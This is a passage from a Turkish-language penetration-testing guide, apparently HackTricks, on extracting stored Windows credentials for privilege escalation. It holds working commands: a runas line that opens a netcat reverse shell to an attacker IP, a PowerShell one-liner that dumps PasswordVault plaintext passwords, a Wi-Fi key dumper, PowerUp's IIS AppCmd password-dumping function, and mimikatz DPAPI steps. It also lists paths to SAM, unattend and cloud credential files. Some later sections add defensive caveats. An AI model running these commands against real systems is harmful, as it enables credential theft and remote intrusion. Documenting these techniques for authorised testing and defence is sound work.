Makinede depolanan kimlik bilgilerini listelemek için `cmdkey` komutunu kullanın.

```bash
cmdkey /list
Currently stored credentials:
 Target: Domain:interactive=WORKGROUP\Administrator
 Type: Domain Password
 User: WORKGROUP\Administrator
```

Ardından, kaydedilmiş kimlik bilgilerini kullanmak için `runas` komutunu `/savecred` seçeneğiyle kullanabilirsiniz. Aşağıdaki örnek, bir SMB paylaşımı üzerinden uzak bir ikili dosyayı çağırır.

```bash
runas /savecred /user:WORKGROUP\Administrator "\\10.XXX.XXX.XXX\SHARE\evil.exe"
```

Sağlanan bir kimlik bilgisi kümesiyle `runas` kullanma.

```bash
C:\Windows\System32\runas.exe /env /noprofile /user:<username> <password> "c:\users\Public\nc.exe -nc <attacker-ip> 4444 -e cmd.exe"
```

mimikatz, lazagne, [credentialfileview](https://www.nirsoft.net/utils/credentials_file_view.html), [VaultPasswordView](https://www.nirsoft.net/utils/vault_password_view.html) uygulamalarının veya [Empire Powershells modülünün](https://github.com/EmpireProject/Empire/blob/master/data/module_source/credentials/dumpCredStore.ps1) kullanıldığını unutmayın.

### <span class="translation-source-anchor" id="uwp-passwordvault--credential-locker"></span>UWP PasswordVault / Kimlik Bilgisi Kasası

Modern Windows UWP uygulamaları, Microsoft Edge ve modern sistem hizmetleri; kimlik doğrulama belirteçlerini ve açık metin parolalarını Universal Windows Platform (UWP) `PasswordVault` içinde (ayrıca `vaultcmd` içinde `Web Credentials` olarak da sunulur) saklar. Bu depolama alanı oturumdan yalıtılmıştır ve yönetici veya `SeDebugPrivilege` hakları olmadan yerel olarak çözülebilir.

Saklanan tüm kullanıcı adlarını ve açık metin parolalarını anında döküp çözmek için bu PowerShell komutunu kullanıcının etkin oturumunda çalıştırın:

```ps1
[void][Windows.Security.Credentials.PasswordVault,Windows.Security.Credentials,ContentType=WindowsRuntime]; $v = New-Object Windows.Security.Credentials.PasswordVault; $v.RetrieveAll() | ForEach-Object { try { $_.RetrievePassword(); $_ } catch {} } | Select-Object Resource, UserName, Password | Format-List
```

### DPAPI

**Veri Koruma API'si (DPAPI)** , verilerin simetrik şifrelenmesine yönelik bir yöntem sağlar ve Windows işletim sisteminde çoğunlukla asimetrik özel anahtarların simetrik şifrelenmesi için kullanılır. Bu şifreleme, entropiye önemli katkıda bulunmak için kullanıcı veya sistem gizli bilgisinden yararlanır.

**DPAPI, kullanıcının oturum açma sırlarından türetilen simetrik bir anahtar aracılığıyla anahtarların şifrelenmesini sağlar**. Sistem şifrelemesi senaryolarında sistemin etki alanı kimlik doğrulama sırlarından yararlanır.

DPAPI kullanılarak şifrelenen kullanıcı RSA anahtarları, `%APPDATA%\Microsoft\Protect\{SID}` dizininde saklanır; burada `{SID}`, kullanıcının [Güvenlik Tanımlayıcısıdır](https://en.wikipedia.org/wiki/Security_Identifier). **Aynı dosyada kullanıcının özel anahtarlarını koruyan ana anahtarla birlikte bulunan DPAPI anahtarı** genellikle 64 baytlık rastgele veriden oluşur. (Bu dizine erişimin kısıtlı olduğunu ve içeriğinin CMD'deki `dir` komutuyla listelenemediğini, ancak PowerShell aracılığıyla listelenebildiğini unutmayın).

```bash
Get-ChildItem  C:\Users\USER\AppData\Roaming\Microsoft\Protect\
Get-ChildItem  C:\Users\USER\AppData\Local\Microsoft\Protect\
```

Şifreyi çözmek için uygun bağımsız değişkenlerle (`/pvk` veya `/rpc`) **mimikatz modülünü** `dpapi::masterkey` kullanabilirsiniz.

**Ana parola tarafından korunan kimlik bilgisi dosyaları** genellikle şu konumlarda bulunur:

```bash
dir C:\Users\username\AppData\Local\Microsoft\Credentials\
dir C:\Users\username\AppData\Roaming\Microsoft\Credentials\
Get-ChildItem -Hidden C:\Users\username\AppData\Local\Microsoft\Credentials\
Get-ChildItem -Hidden C:\Users\username\AppData\Roaming\Microsoft\Credentials\
```

Şifreyi çözmek için uygun `/masterkey` parametresiyle **mimikatz modülünü** `dpapi::cred` kullanabilirsiniz.\
(root yetkisine sahipseniz) `sekurlsa::dpapi` modülüyle **bellekten** çok sayıda DPAPI **ana anahtarını** **çıkarabilirsiniz** .


{{#ref}}
dpapi-extracting-passwords.md
{{#endref}}

### <span class="translation-source-anchor" id="powershell-credentials"></span>PowerShell Kimlik Bilgileri

**PowerShell kimlik bilgileri** , şifrelenmiş kimlik bilgilerini kolayca saklamak için sıklıkla **betik yazma** ve otomasyon görevlerinde kullanılır. Kimlik bilgileri **DPAPI** kullanılarak korunur; bu da genellikle yalnızca oluşturuldukları bilgisayarda aynı kullanıcı tarafından çözülebilecekleri anlamına gelir.

Dışa aktarılan kimlik bilgisi herhangi bir dosya adına veya `.xml` yoluna sahip olabilir. Bir betik veya dosya envanteri bunlardan birini gösterdiğinde, `C:\Users` olduğunu varsaymak yerine hesabın gerçek profil dizinini bulun: [Windows profilleri başka konumlara yerleştirebilir](https://learn.microsoft.com/en-us/windows/win32/shell/profiles-directory). Okunabilir bir dosya yalnızca ipucu niteliğindedir; [Windows'taki `Export-Clixml`, şifrelenmiş kimlik bilgisini dışa aktaran kullanıcıya ve bilgisayara bağlar](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.utility/export-clixml); kurtarılan her hesabın hedef hizmette ayrıca geçerli erişim haklarına sahip olması gerekir. Rutin envanter çıkarma sırasında şifrelenmiş veya açık metin değerlerini yazdırmadan önce yolları ve ACL'leri inceleyin.

Bir dosyada bulunan PowerShell kimlik bilgilerini **çözmek** için şunu yapabilirsiniz:

```bash
PS C:\> $credential = Import-Clixml -Path 'C:\pass.xml'
PS C:\> $credential.GetNetworkCredential().username

john

PS C:\htb> $credential.GetNetworkCredential().password

JustAPWD!
```

### <span class="translation-source-anchor" id="wifi"></span>Wi-Fi

```bash
#List saved Wifi using
netsh wlan show profile
#To get the clear-text password use
netsh wlan show profile <SSID> key=clear
#Oneliner to extract all wifi passwords
cls & echo. & for /f "tokens=3,* delims=: " %a in ('netsh wlan show profiles ^| find "Profile "') do @echo off > nul & (netsh wlan show profiles name="%b" key=clear | findstr "SSID Cipher Content" | find /v "Number" & echo.) & @echo on*
```

### <span class="translation-source-anchor" id="saved-rdp-connections"></span>Kaydedilmiş RDP Bağlantıları

Bunları `HKEY_USERS\<SID>\Software\Microsoft\Terminal Server Client\Servers\`\
 konumunda ve `HKCU\Software\Microsoft\Terminal Server Client\Servers\` içinde bulabilirsiniz

### <span class="translation-source-anchor" id="recently-run-commands"></span>Son Çalıştırılan Komutlar

```
HCU\<SID>\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\RunMRU
HKCU\<SID>\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\RunMRU
```

### <span class="translation-source-anchor" id="remote-desktop-credential-manager"></span>**Uzak Masaüstü Kimlik Bilgisi Yöneticisi**

```
%localappdata%\Microsoft\Remote Desktop Connection Manager\RDCMan.settings
```

Uygun `/masterkey` ile Mimikatz **`dpapi::rdg`** modülünü kullanarak **tüm .rdg dosyalarının şifresini çözün**\
Mimikatz `sekurlsa::dpapi` modülüyle bellekteki **birçok DPAPI ana anahtarını ayıklayabilirsiniz**

**mRemoteNG farklı bir bağlantı deposu kullanır.** `%APPDATA%\mRemoteNG` altındaki ve kullanıcı Belgeleri'ndeki okunabilir XML dosyalarını, `config.xml` gibi sıradan adlara sahip dosyalar da dahil olmak üzere inceleyin. Bir XML dosyasını kimlik bilgisi adayı olarak değerlendirmeden önce bağlantı şemasını ve şifrelenmiş `Password` özniteliklerini belirleyin. Saklanan değer bir DPAPI/RDCMan parolası değildir; kurtarma, dosyanın şifreleme ayarlarına ve özel bir ana parola kullanılıp kullanılmadığına bağlıdır. Geniş kapsamlı taramalar sırasında şifrelenmiş değerleri yazdırmaktan kaçının.

**Remote Desktop Plus profil dışa aktarımları** da kullanıcı dizinlerinde veya paylaşılan bir yönetim klasöründe okunabilir olabilir. Eski bir `profiles.xml` dışa aktarımında `Data/Profile` girdileri ile `ProfileName`, `Password` ve `Secure` öğeleri bulunur. Boş olmayan bir parola öğesini, yazdırmadan ve düz metin olduğunu varsaymadan, bir kimlik bilgisi adayı olarak değerlendirin: [üreticinin notlarına](https://www.donkz.nl/) göre profil koruması, profili oluşturan hesaba ve bilgisayara bağlanabilir veya daha gevşek yapılandırılabilir. Dosyaya güvenmeden önce kaynağını ve kurtarma koşullarını doğrulayın.

### <span class="translation-source-anchor" id="sticky-notes"></span>Yapışkan Notlar

Kullanıcılar Windows iş istasyonlarında parolaları ve diğer bilgileri **kaydetmek** için sıklıkla Sticky Notes uygulamasını kullanır ve bunun bir veritabanı dosyası olduğunun farkında değildir. Bu dosya `C:\Users\<user>\AppData\Local\Packages\Microsoft.MicrosoftStickyNotes_8wekyb3d8bbwe\LocalState\plum.sqlite` konumunda bulunur ve aranıp incelenmeye her zaman değer.

Kullanıcılar bazen yapışkan not uygulamalarında parolaları ve diğer bilgileri kaydeder. Microsoft'un paketlenmiş Sticky Notes uygulaması notları genellikle `C:\Users\<user>\AppData\Local\Packages\Microsoft.MicrosoftStickyNotes_8wekyb3d8bbwe\LocalState\plum.sqlite` konumunda saklar; eski veya farklı uygulamalar, LevelDB dahil başka kullanıcı profili depoları kullanabilir. Eksik bir SQLite dosyasının notların bulunmadığı anlamına geldiğini varsaymadan önce yüklü uygulamayı ve depolama biçimini belirleyin.

Sticky Notes SQLite write-ahead logging kullanıyorsa, yalnızca `plum.sqlite` dosyasının kopyalanması, yakın zamanda kaydedilmiş notları dışarıda bırakabilir. Eşleşen `plum.sqlite-wal` dosyasını veritabanının tutarlı bir kopyasıyla birlikte saklayın ve mevcutsa `plum.sqlite-shm` dosyasını da ekleyin; paylaşılan bellek dizini yeniden oluşturulabilir, ancak WAL veritabanının kalıcı durumunun bir parçasıdır. Bkz. [SQLite'ın WAL belgeleri](https://www.sqlite.org/wal.html). Hesap adı veya parola içeren bir not, yalnızca olası bir kimlik bilgisine işaret eder: hesabı, izin verilen erişimi ve parolanın yeniden kullanılıp kullanılmadığını ayrı ayrı doğrulayın. Şifrelenmiş bir parola yöneticisi kaydının daha yüksek ayrıcalıklı bir oturum açmayı kanıtlayabilmesi için ayrıca gerçek şifre çözme anahtarı ve uygulamaya özgü yorumlama gerekir.

### AppCmd.exe

**AppCmd.exe'den parolaları kurtarmak için Yönetici olmanız ve Yüksek Bütünlük düzeyinde çalıştırmanız gerektiğini unutmayın.**\
**AppCmd.exe** , `%systemroot%\system32\inetsrv\` dizininde bulunur.\
Bu dosya varsa, bazı **kimlik bilgileri** yapılandırılmış ve **kurtarılabilir** olabilir.

Bu kod [**PowerUP**](https://github.com/PowerShellMafia/PowerSploit/blob/master/Privesc/PowerUp.ps1)'tan alınmıştır:

```bash
function Get-ApplicationHost {
    $OrigError = $ErrorActionPreference
    $ErrorActionPreference = "SilentlyContinue"

    # Check if appcmd.exe exists
    if (Test-Path  ("$Env:SystemRoot\System32\inetsrv\appcmd.exe")) {
        # Create data table to house results
        $DataTable = New-Object System.Data.DataTable

        # Create and name columns in the data table
        $Null = $DataTable.Columns.Add("user")
        $Null = $DataTable.Columns.Add("pass")
        $Null = $DataTable.Columns.Add("type")
        $Null = $DataTable.Columns.Add("vdir")
        $Null = $DataTable.Columns.Add("apppool")

        # Get list of application pools
        Invoke-Expression "$Env:SystemRoot\System32\inetsrv\appcmd.exe list apppools /text:name" | ForEach-Object {

            # Get application pool name
            $PoolName = $_

            # Get username
            $PoolUserCmd = "$Env:SystemRoot\System32\inetsrv\appcmd.exe list apppool " + "`"$PoolName`" /text:processmodel.username"
            $PoolUser = Invoke-Expression $PoolUserCmd

            # Get password
            $PoolPasswordCmd = "$Env:SystemRoot\System32\inetsrv\appcmd.exe list apppool " + "`"$PoolName`" /text:processmodel.password"
            $PoolPassword = Invoke-Expression $PoolPasswordCmd

            # Check if credentials exists
            if (($PoolPassword -ne "") -and ($PoolPassword -isnot [system.array])) {
                # Add credentials to database
                $Null = $DataTable.Rows.Add($PoolUser, $PoolPassword,'Application Pool','NA',$PoolName)
            }
        }

        # Get list of virtual directories
        Invoke-Expression "$Env:SystemRoot\System32\inetsrv\appcmd.exe list vdir /text:vdir.name" | ForEach-Object {

            # Get Virtual Directory Name
            $VdirName = $_

            # Get username
            $VdirUserCmd = "$Env:SystemRoot\System32\inetsrv\appcmd.exe list vdir " + "`"$VdirName`" /text:userName"
            $VdirUser = Invoke-Expression $VdirUserCmd

            # Get password
            $VdirPasswordCmd = "$Env:SystemRoot\System32\inetsrv\appcmd.exe list vdir " + "`"$VdirName`" /text:password"
            $VdirPassword = Invoke-Expression $VdirPasswordCmd

            # Check if credentials exists
            if (($VdirPassword -ne "") -and ($VdirPassword -isnot [system.array])) {
                # Add credentials to database
                $Null = $DataTable.Rows.Add($VdirUser, $VdirPassword,'Virtual Directory',$VdirName,'NA')
            }
        }

        # Check if any passwords were found
        if( $DataTable.rows.Count -gt 0 ) {
            # Display results in list view that can feed into the pipeline
            $DataTable |  Sort-Object type,user,pass,vdir,apppool | Select-Object user,pass,type,vdir,apppool -Unique
        }
        else {
            # Status user
            Write-Verbose 'No application pool or virtual directory passwords were found.'
            $False
        }
    }
    else {
        Write-Verbose 'Appcmd.exe does not exist in the default location.'
        $False
    }
    $ErrorActionPreference = $OrigError
}
```

### SCClient / SCCM

`C:\Windows\CCM\SCClient.exe` dosyasının mevcut olup olmadığını kontrol edin.\
Yükleyiciler **SYSTEM ayrıcalıklarıyla** çalıştırılır; çoğu **DLL Sideloading'e karşı savunmasızdır (Bilgi kaynağı:** [**https://github.com/enjoiz/Privesc**](https://github.com/enjoiz/Privesc)).

```bash
$result = Get-WmiObject -Namespace "root\ccm\clientSDK" -Class CCM_Application -Property * | select Name,SoftwareVersion
if ($result) { $result }
else { Write "Not Installed." }
```

## <span class="translation-source-anchor" id="files-and-registry-credentials"></span>Dosyalar ve Kayıt Defteri (Kimlik Bilgileri)

### <span class="translation-source-anchor" id="support-tool-registry-credential-artifacts"></span>Destek aracı kayıt defteri kimlik bilgisi kalıntıları

Bazı eski uzaktan destek kurulumları, sabit uygulama kayıt defteri anahtarlarında parolayla ilgili değer adlarını saklar. Örneğin, satıcının [kayıt defteri anahtarı açıklamasına](https://community.teamviewer.com/English/discussion/82264/specification-on-cve-2019-18988) göre, TeamViewer'ın `SecurityPasswordAES` değeri 9'dan önceki sürümlerde yapılandırılmış statik bir oturum parolasını gösteriyordu. Bir değer adı işareti yalnızca incelemeye yönelik bir ipucudur: söz konusu kimlik bilgisini değerlendirmeden önce kurulu sürümü, okunabilir değer verilerini, biçimi ve mevcut kimlik doğrulama davranışını doğrulayın. Uzaktan destek parolasından daha ayrıcalıklı bir Windows hesabına geçiş için ayrıca parolanın gerçekten yeniden kullanılıyor olması ve söz konusu hesap için yetkilendirme gerekir. Şifreli metinleri ve kurtarılan parolaları olağan numaralandırma çıktısına dahil etmeyin.

### <span class="translation-source-anchor" id="shared-spreadsheets-with-protected-sheets"></span>Korunan sayfalar içeren paylaşılan elektronik tablolar

Okunabilir bir paylaşılan çalışma kitabının hesap verileri içerdiğinden şüpheleniliyorsa, **dosya şifrelemesini** çalışma sayfası korumasından veya gizli sütunlardan ayırın. [Microsoft'un belirttiğine](https://support.microsoft.com/en-us/excel/protection-and-security-in-excel) göre, çalışma sayfası koruması düzenlemeyi denetler ve bir güvenlik özelliği değildir; tek başına çalışma kitabı içeriğinin şifrelendiğini göstermez. Yalnızca yetkili ve konuyla ilgili dosyaları inceleyin; geniş kapsamlı numaralandırma sırasında olası gizli bilgileri yazdırmaktan kaçının. Okunabilir bir `.xlsx` yolu, korumalı bir sayfa veya gizli bir sütun tek başına kimlik bilgilerinin var olduğunu ya da herhangi bir hesabın daha yüksek ayrıcalıklara sahip olduğunu kanıtlamaz; gerçek verileri ve mevcut hesap haklarını ayrı ayrı doğrulayın.

### <span class="translation-source-anchor" id="ci-server-retained-change-patches"></span>CI sunucusunda saklanan değişiklik yamaları

Bir CI sunucusu, derleme tamamlandıktan sonra bile gönderilen kaynak değişikliklerini veri dizininde saklayabilir. [TeamCity belgelerinde](https://www.jetbrains.com/help/teamcity/teamcity-data-directory.html) `system/changes`, uzaktan çalıştırma değişikliklerinin saklandığı yer olarak açıklanır; veri dizini yapılandırılabilir ve mutlaka `ProgramData` altında bulunması gerekmez. Okunabilir bir yama, kimlik bilgisi dosyasına, şifreleme anahtarına veya her ikisini de kullanan bir betiğe yapılan kaldırma ya da ekleme başvurularını koruyabilir. Örneğin, PowerShell `ConvertTo-SecureString -Key` iş akışı, AES anahtarının yanı sıra şifrelenmiş dizgeyi de gerektirir; [Microsoft,](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.security/convertfrom-securestring) anahtarın ayrı olarak sağlandığını belgeliyor. Önce yalnızca erişilebilir yama adlarını gözden geçirin; ardından, rutin listeleme çıktısında sırları yazdırmadan, yetkiniz dahilinde ilgili içeriği inceleyin. Bir yama yolu, şifrelenmiş değer veya anahtar başvurusu tek başına geçerli bir kimlik bilgisini ya da daha yüksek ayrıcalıklı erişimi kanıtlamaz. Veri dizini ACL'lerini kısıtlayın ve derleme değişikliklerine sırları eklemekten kaçının.

### <span class="translation-source-anchor" id="custom-local-administrator-password-rotation"></span>Özel yerel yönetici parolası döndürme

Kurum içinde geliştirilmiş bir parola döndürücü, şifrelenmiş bir yerel yönetici parolasını yerel bir hizmette saklarken veri deposu kimlik bilgilerini okunabilir bir `.env` dosyasında veya güncelleyici ikilisinin yanında tutabilir. Güncelleyicinin zamanlanmış görevini, hesabını, yapılandırma ACL'lerini, dinleyicisini ve veri deposu izinlerini birlikte inceleyin. Yalnızca döngüsel arabirimde dinleyen bir veri deposuna, geçerli kimlik bilgilerine sahip yerel bir kullanıcı yine de erişebilir; ancak kimlik doğrulaması tek başına ilgili kayıtları okuma iznini kanıtlamaz. Şifreleme tohumu veya anahtar malzemesi şifreli metnin yanında erişilebiliyorsa, şifrelemeye güvenmeden önce tam anahtar türetme yöntemini inceleyin. Açığa çıkmış bir tohumdan Go'nun [`math/rand`](https://pkg.go.dev/math/rand) paketini kullanarak deterministik biçimde AES anahtarı türeten bir şema, bu parolayı korumaya uygun değildir; Go, bu paketin güvenliğe duyarlı rastgelelik gerektiren işler için uygun olmadığını belgeliyor. Kurtarılan bir parolayı ayrıcalık yükseltme yolu olarak değerlendirmeden önce, parolanın güncel olduğunu ve yerel Administrators grubu hesabına ait olduğunu doğrulayın. Zamanlanmış bir görev, `.env` yolu veya şifrelenmiş bir veri bloğu bu koşulların hiçbirini tek başına kanıtlamaz. Parolaları ve anahtar malzemesini rutin listeleme çıktısının dışında tutun.

Yönetilen yerel yönetici parolaları için [Windows LAPS](https://learn.microsoft.com/en-us/windows-server/identity/laps/laps-concepts-overview) kullanın. Dizin veya Entra destekli depolama alanı ve erişim denetimleri, özel bir yerel veri deposununkilerden farklıdır; [Elasticsearch rolleri](https://www.elastic.co/guide/en/elasticsearch/reference/current/authorization.html/) de kimliği doğrulanmış bir veri deposu kullanıcısının belirli bir dizini okuyup okuyamayacağını belirler.

### <span class="translation-source-anchor" id="java-server-plugin-archives-and-credential-reuse"></span>Java sunucusu eklenti arşivleri ve kimlik bilgilerinin yeniden kullanımı

Bazı Java sunucusu eklentileri, sunucunun `plugins` dizininde JAR arşivleri olarak dağıtılır. Okunabilir özel bir eklenti, gömülü bir hizmet kimlik bilgisi içeren yapılandırma veya bayt kodu barındırabilir. Arşivi yalnızca yetkiniz varsa inceleyin ve kurtarılan sırları rutin listeleme çıktısının dışında tutun. Bir eklenti yolu tek başına bir sırrın varlığını kanıtlamaz; kurtarılan bir hizmet parolası da yalnızca daha ayrıcalıklı bir hesap için geçerliyse daha yüksek ayrıcalıklar sağlar. İlgili dosya ACL'lerini denetleyin ve yeniden kullanılan kimlik bilgilerini farklı sırlarla değiştirin. Dizin düzeni için [PaperMC'nin eklenti kurulum kılavuzuna](https://docs.papermc.io/paper/adding-plugins/), arşiv içeriği içinse [Oracle'ın JAR belgelerine](https://docs.oracle.com/javase/8/docs/technotes/guides/jar/index.html) bakın.

### <span class="translation-source-anchor" id="openfire-embedded-database-credentials"></span>Openfire gömülü veritabanı kimlik bilgileri

Gömülü veritabanı kullanan bir Openfire kurulumu, `openfire.script` dosyasını `Openfire\embedded-db` altında tutabilir. Geçerli hesap dosyayı okuyabiliyorsa `OFUSER` kayıtlarını ve `passwordKey` özelliğini birlikte inceleyin. Openfire'ın [kullanıcı sağlayıcısı belgelerine](https://download.igniterealtime.org/openfire/docs/latest/documentation/javadoc/org/jivesoftware/openfire/user/DefaultUserProvider.html) göre parolalar düz metin olarak saklanabilir veya bu özellikte tutulan bir anahtarla şifrelenebilir. Kurtarılan bir parola, yalnızca daha yüksek ayrıcalıklı bir kimlik için hâlâ geçerliyse ayrıcalık yükseltme açısından önem taşır; tek başına dosya adı ne dosyayı okuyabildiğinizi ne de kimlik bilgilerinin yeniden kullanıldığını kanıtlar. Yol, envanter için bir ipucudur; veritabanı içeriğini ve kimlik bilgilerini rutin numaralandırma çıktısına eklemeyin.

Ayrı `Openfire\conf\openfire.xml` dosyası, harici bir veritabanı kullanıldığında bile yönetici konsolunun yapılandırılmış bağlantı noktalarını ve bağlanma arayüzünü ortaya çıkarabilir. Openfire genellikle yönetici konsolunu döngüsel arabirime bağlar; dinleyici çalışıyorsa yerel bir hesap yine de bu adrese erişebilir. Gerçek dinleyiciyi, yetkili yönetici rolünü, eklenti yükleme politikasını ve Openfire hizmetinin kimliğini birlikte denetleyin. Eklenti yükleyebilen bir yönetici, eklenti kodunun hizmet bağlamında çalışmasına neden olabilir; hizmet LocalSystem olarak çalışıyorsa bu bağlam yüksek ayrıcalıklara sahip olabilir. Eşleşen bir hesap parolası veya okunabilir bir yapılandırma yolu tek başına yönetici konsoluna erişimi ya da kod yürütmeyi kanıtlamaz. Sağlayıcının [kurulum ve eklenti yönetimi kılavuzuna](https://download.igniterealtime.org/openfire/docs/latest/documentation/install-guide.html) ve [eklenti yükleme API özelliğine](https://download.igniterealtime.org/openfire/docs/latest/documentation/javadoc/org/jivesoftware/admin/servlet/PluginServlet.html) bakın.

### <span class="translation-source-anchor" id="forensic-management-server-configuration"></span>Adli inceleme yönetim sunucusu yapılandırması

Genellikle `server.config.yaml` olarak adlandırılan Velociraptor sunucu yapılandırmaları, dahili CA'nın `CA.private_key` öğesini içerebilir. Daha düşük ayrıcalıklı bir kullanıcı bu anahtarı okuyabiliyorsa API istemci sertifikası oluşturabilir. Bunun daha yüksek ayrıcalıklara yol açıp açmayacağı sunucunun kullanıcı rollerine, API erişilebilirliğine ve sunucunun veya hedef aracının hangi kimlikle çalıştığına bağlıdır. İstemci yapılandırması farklı bilgiler içerir; böyle bir yapılandırmanın bulunması sunucu CA'sına erişimi kanıtlamaz. Bazı dağıtımlarda CA özel anahtarı çevrimdışı tutulur; bu nedenle okunabilir bir sunucu yapılandırmasında imzalama anahtarı bulunmayabilir.

Bir Windows sunucusunda, kurulum dizinindeki **sunucu** yapılandırmasının ve korumalı yedek kopyaların ACL'sini inceleyin. Olası konumlardan biri `%ProgramFiles%\VelociraptorServer\server.config.yaml` dizinidir; farklıysa hizmet için yapılandırılmış yolu kullanın. Geçerli kimliğin dosyayı okuyabildiğini ve `CA.private_key` öğesinin gerçekten mevcut olduğunu doğrulayın. Özel anahtarı günlüklerde veya numaralandırma çıktısında göstermeyin. Satıcının `config api_client` iş akışı, istemci sertifikası oluşturmak için CA anahtarını kullanır; ancak sunucu tarafında etkin bir rol de gerekir. Böyle bir rol oluşturmak veya değiştirmek, veri deposuna yazma erişimi ya da sunucunun yeniden başlatılmasını gerektirebilir. Mevcut ayrıcalıklı bir sunucu kimliği, bu yazma işlemleri yapılamadığında bile bir yol sunabilir. Yürütme haklarına sahip API sorguları, ilgili sunucu veya aracı bağlamında çalışır; bu bağlamda yüksek ayrıcalıklar bulunabilir.

Sunucu yapılandırmasını ve yedeklerini kısıtlayıcı ACL'lerle koruyun, mümkünse CA imzalama anahtarını çevrimdışı tutun ve API rollerini ve dinleyici erişimini sınırlandırın. [Velociraptor API belgelerine](https://docs.velociraptor.app/docs/server_automation/server_api/) ve [güvenlik yapılandırma kılavuzuna](https://docs.velociraptor.app/docs/deployment/security/) bakın.

### <span class="translation-source-anchor" id="putty-creds"></span>Putty Kimlik Bilgileri

```bash
reg query "HKCU\Software\SimonTatham\PuTTY\Sessions" /s | findstr "HKEY_CURRENT_USER HostName PortNumber UserName PublicKeyFile PortForwardings ConnectionSharing ProxyPassword ProxyUsername" #Check the values saved in each session, user/password could be there
```

Solar-PuTTY ayrı bir oturum yöneticisidir. Yerel şifrelenmiş deposu `%APPDATA%\SolarWinds\FreeTools\Solar-PuTTY\data.dat` konumunda olabilir; dışa aktarılan oturum yedeği ise `sessions-backup.dat` olarak adlandırılıp başka bir yere kaydedilebilir. [SolarWinds'in dışa aktarma kılavuzunda](https://thwack.solarwinds.com/discussion/comment/115591), dışa aktarımların parolayla şifrelendiği ve oturumlar, anahtarlar, betikler, etiketler ve ilişkiler içerebileceği belirtiliyor; [destek forumunda](https://thwack.solarwinds.com/discussion/4520/saved-session-lost) ise yerel deponun konumu belirtiliyor. Önce dosya izinlerini ve yolları kontrol edin. Bu dosyalardan herhangi birini bulmak, parolasını ortaya çıkarmaz veya kaydedilmiş herhangi bir kimlik bilgisinin hâlâ geçerli olduğunu ya da daha yüksek ayrıcalıklara sahip olduğunu kanıtlamaz.

### <span class="translation-source-anchor" id="putty-ssh-host-keys"></span>Putty SSH Ana Bilgisayar Anahtarları

```
reg query HKCU\Software\SimonTatham\PuTTY\SshHostKeys\
```

### <span class="translation-source-anchor" id="ssh-keys-in-registry"></span>Kayıt defterindeki SSH anahtarları

SSH özel anahtarları `HKCU\Software\OpenSSH\Agent\Keys` kayıt defteri anahtarında saklanabilir; bu nedenle orada ilginç bir şey olup olmadığını kontrol edin:

```bash
reg query 'HKEY_CURRENT_USER\Software\OpenSSH\Agent\Keys'
```

Bu yolda herhangi bir girdi bulursanız, bu muhtemelen kaydedilmiş bir SSH anahtarıdır. Şifrelenmiş olarak saklanır, ancak [https://github.com/ropnop/windows_sshagent_extract](https://github.com/ropnop/windows_sshagent_extract) kullanılarak kolayca çözülebilir.\
Bu teknik hakkında daha fazla bilgi: [https://blog.ropnop.com/extracting-ssh-private-keys-from-windows-10-ssh-agent/](https://blog.ropnop.com/extracting-ssh-private-keys-from-windows-10-ssh-agent/)<sup>[[37]](#references)</sup>

`ssh-agent` hizmeti çalışmıyorsa ve açılışta otomatik olarak başlamasını istiyorsanız şu komutu çalıştırın:

```bash
Get-Service ssh-agent | Set-Service -StartupType Automatic -PassThru | Start-Service
```

> [!TIP]
> Bu teknik artık geçerli değil gibi görünüyor. Bazı SSH anahtarları oluşturup `ssh-add` ile ekledim ve SSH üzerinden bir makinede oturum açtım. Kayıt defteri HKCU\Software\OpenSSH\Agent\Keys mevcut değil ve Procmon, asimetrik anahtar kimlik doğrulaması sırasında `dpapi.dll` kullanımını tespit etmedi.

### <span class="translation-source-anchor" id="unattended-files"></span>Katılımsız dosyalar

```
C:\Windows\sysprep\sysprep.xml
C:\Windows\sysprep\sysprep.inf
C:\Windows\sysprep.inf
C:\Windows\Panther\Unattended.xml
C:\Windows\Panther\Unattend.xml
C:\Windows\Panther\Unattend\Unattend.xml
C:\Windows\Panther\Unattend\Unattended.xml
C:\Windows\System32\Sysprep\unattend.xml
C:\Windows\System32\Sysprep\unattended.xml
C:\unattend.txt
C:\unattend.inf
dir /s *sysprep.inf *sysprep.xml *unattended.xml *unattend.xml *unattend.txt 2>nul
```

Bu dosyaları **metasploit** kullanarak da arayabilirsiniz: _post/windows/gather/enum_unattend_

Örnek içerik:

```xml
<component name="Microsoft-Windows-Shell-Setup" publicKeyToken="31bf3856ad364e35" language="neutral" versionScope="nonSxS" processorArchitecture="amd64">
    <AutoLogon>
     <Password>U2VjcmV0U2VjdXJlUGFzc3dvcmQxMjM0Kgo==</Password>
     <Enabled>true</Enabled>
     <Username>Administrateur</Username>
    </AutoLogon>

    <UserAccounts>
     <LocalAccounts>
      <LocalAccount wcm:action="add">
       <Password>*SENSITIVE*DATA*DELETED*</Password>
       <Group>administrators;users</Group>
       <Name>Administrateur</Name>
      </LocalAccount>
     </LocalAccounts>
    </UserAccounts>
```

### <span class="translation-source-anchor" id="sam--system-backups"></span>SAM ve SYSTEM yedekleri

```bash
# Usually %SYSTEMROOT% = C:\Windows
%SYSTEMROOT%\repair\SAM
%SYSTEMROOT%\System32\config\RegBack\SAM
%SYSTEMROOT%\System32\config\SAM
%SYSTEMROOT%\repair\system
%SYSTEMROOT%\System32\config\SYSTEM
%SYSTEMROOT%\System32\config\RegBack\system
```

Okunabilir Windows Görüntüleme (`.wim`) yedekleme dosyaları çevrimdışı `SAM`, `SECURITY` ve `SYSTEM` hive'larını da içerebilir. Yerel olarak erişilebilen yedekleme veya görüntü dizinlerine öncelik verin ve herhangi bir şeyi çıkarmadan önce bir görüntünün **üye adlarını** inceleyin; yalnızca `.wim` dosya adının bulunması hive'ların açığa çıktığını kanıtlamaz ve standart `install.wim`, `boot.wim` ve kurtarma görüntüleri sık rastlanan yanıltıcı izlerdir. SMB paylaşımı ayrı bir erişim yoludur ve yalnızca söz konusu paylaşım kapsam içindeyse kontrol edilmelidir. Microsoft'un [Windows imajı kılavuzuna](https://learn.microsoft.com/en-us/windows-hardware/manufacture/desktop/work-with-windows-images) ve [kayıt defteri kovanı dosyası başvurusuna](https://learn.microsoft.com/en-us/windows/win32/sysinfo/registry-hives) bakın.

### <span class="translation-source-anchor" id="cloud-credentials"></span>Bulut Kimlik Bilgileri

```bash
#From user home
.aws\credentials
AppData\Roaming\gcloud\credentials.db
AppData\Roaming\gcloud\legacy_credentials
